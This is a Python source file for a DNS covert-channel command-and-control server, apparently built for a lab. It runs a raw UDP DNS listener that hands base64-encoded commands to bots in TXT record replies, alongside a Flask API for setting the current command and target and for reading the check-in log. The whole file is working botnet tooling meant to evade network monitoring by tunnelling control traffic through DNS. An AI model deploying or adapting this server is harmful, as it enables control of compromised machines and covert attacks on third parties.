import socket
import threading
import base64
import datetime
from flask import Flask, jsonify, request

app = Flask(__name__)

# DNS covert channel — commands hidden in TXT record responses
# Bot encodes checkin as subdomain: <base64_device_id>.c2.lab.local
# Server responds with TXT record containing base64 encoded command

# Current command for bots
current_command = {"cmd": "idle", "target": ""}
dns_query_log = []

# --- DNS Server ---
def parse_dns_query(data):
    try:
        # Extract domain name from DNS query packet
        domain_parts = []
        i = 12  # Skip DNS header
        while data[i] != 0:
            length = data[i]
            i += 1
            part = data[i:i+length].decode('utf-8', errors='ignore')
            domain_parts.append(part)
            i += length
        return '.'.join(domain_parts)
    except:
        return "unknown"

def build_dns_response(data, command):
    try:
        # Build DNS response with TXT record containing encoded command
        encoded_cmd = base64.b64encode(command.encode()).decode()

        # DNS response header
        transaction_id = data[:2]
        flags = b'\x81\x80'         # Standard response
        questions = b'\x00\x01'
        answer_rrs = b'\x00\x01'
        authority = b'\x00\x00'
        additional = b'\x00\x00'

        header = transaction_id + flags + questions + answer_rrs + authority + additional

        # Copy question section
        question_end = 12
        while data[question_end] != 0:
            question_end += data[question_end] + 1
        question_end += 5
        question = data[12:question_end]

        # TXT record answer
        name = b'\xc0\x0c'          # Pointer to domain in question
        rtype = b'\x00\x10'         # TXT record
        rclass = b'\x00\x01'        # IN class
        ttl = b'\x00\x00\x00\x1e'  # 30 seconds TTL
        txt_data = encoded_cmd.encode()
        txt_len = len(txt_data)
        rdlength = (txt_len + 1).to_bytes(2, 'big')
        rdata = bytes([txt_len]) + txt_data

        answer = name + rtype + rclass + ttl + rdlength + rdata
        return header + question + answer
    except Exception as e:
        print(f"Error building DNS response: {e}")
        return None

def dns_server():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(('0.0.0.0', 53))
    print("[*] DNS C2 server listening on port 53")

    while True:
        try:
            data, addr = sock.recvfrom(512)
            domain = parse_dns_query(data)

            # Log the query
            log_entry = {
                "time": str(datetime.datetime.now()),
                "from": addr[0],
                "query": domain,
                "command_sent": current_command["cmd"]
            }
            dns_query_log.append(log_entry)
            print(f"[DNS] Query from {addr[0]}: {domain}")

            # Decode bot ID from subdomain if present
            # Format: <base64_id>.c2.lab.local
            cmd_str = f"{current_command['cmd']}:{current_command['target']}"
            response = build_dns_response(data, cmd_str)

            if response:
                sock.sendto(response, addr)
        except Exception as e:
            print(f"DNS error: {e}")

# Start DNS server in background thread
t = threading.Thread(target=dns_server, daemon=True)
t.start()

# --- Flask management API ---
@app.route('/')
def index():
    return jsonify({
        "service": "DNS Covert Channel C2",
        "dns_port": 53,
        "api_port": 8080,
        "current_command": current_command,
        "total_queries": len(dns_query_log)
    })

@app.route('/cmd/set', methods=['POST'])
def set_command():
    data = request.json
    current_command['cmd'] = data.get('cmd', 'idle')
    current_command['target'] = data.get('target', '')
    print(f"[+] DNS C2 command updated: {current_command}")
    return jsonify({"status": "updated", "command": current_command})

@app.route('/log', methods=['GET'])
def view_log():
    return jsonify({
        "total_queries": len(dns_query_log),
        "log": dns_query_log[-50:]  # Last 50 queries
    })

@app.route('/cmd/current', methods=['GET'])
def current_cmd():
    return jsonify(current_command)

if __name__ == '__main__':
    print("[*] DNS C2 Flask API starting on port 8080")
    app.run(host='0.0.0.0', port=8080)
